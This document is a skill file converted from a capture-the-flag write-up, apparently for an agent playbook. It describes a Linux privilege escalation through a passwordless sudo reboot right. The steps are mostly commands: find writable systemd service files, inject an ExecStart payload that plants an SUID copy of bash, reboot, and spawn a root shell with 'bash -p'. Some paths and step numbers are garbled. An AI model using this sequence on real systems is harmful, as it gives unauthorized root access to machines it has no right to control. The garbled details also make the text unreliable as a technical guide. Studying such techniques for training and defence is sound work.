---
id: challenge-sudo-reboot-privilege-escalation-4b5904
name: sudo reboot privilege escalation
description: If we can execute "reboot" command as root, we can escalate to privileges.
category: pwn
triggers: [sudo reboot privilege escalation, mitigations, unknown, sudo, reboot, privilege, escalation]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-858fb0afce93
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo reboot privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-858fb0afce93.json` (`TECH-EF51D4732D380F32`)
**Source validation:** `imported`

## When to use

- sudo reboot privilege escalation
- mitigations
- Unknown

## Steps

### 1. Investigation

If we can execute "reboot" command as root, we can escalate to privileges.

```bash
sudo -l

(ALL) NOPASSWD: /usr/sbin/reboot
```

### 2. 1. Find Service Config Files Which Are Writable

We need to look for the system service config file which are writable.

```bash
find / -writable -name "*.service" 2>/dev/null

/etc/systemd/system/example.service
```

### 3. 2. Insert a Payload

If we find a writable file, we can inject a payload into Service.ExecStart.

```bash
# /etc/systemd/systm/example.service
[Unit]
Description=Zeno monitoring

[Service]
Type=simple
User=root
ExecStart=/bin/bash -c 'cp /bin/bash /home//bash; chmod +xs /home//bash'

[Install]
WantedBy=multi-user.target
```

### 4. 3. Reboot and Get a Root Shell

Now reboot as root. After the system rebooted, the command in the ExecStart will be executed. Now we should get a root shell by executing the copied bash command.

```bash
sudo /usr/sbin/reboot
```

### 5. 3. Reboot and Get a Root Shell (command 2)

Now reboot as root. After the system rebooted, the command in the ExecStart will be executed. Now we should get a root shell by executing the copied bash command.

```bash
/home//bash -p
```

## Placeholders to review

`ALL`, `NOPASSWD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
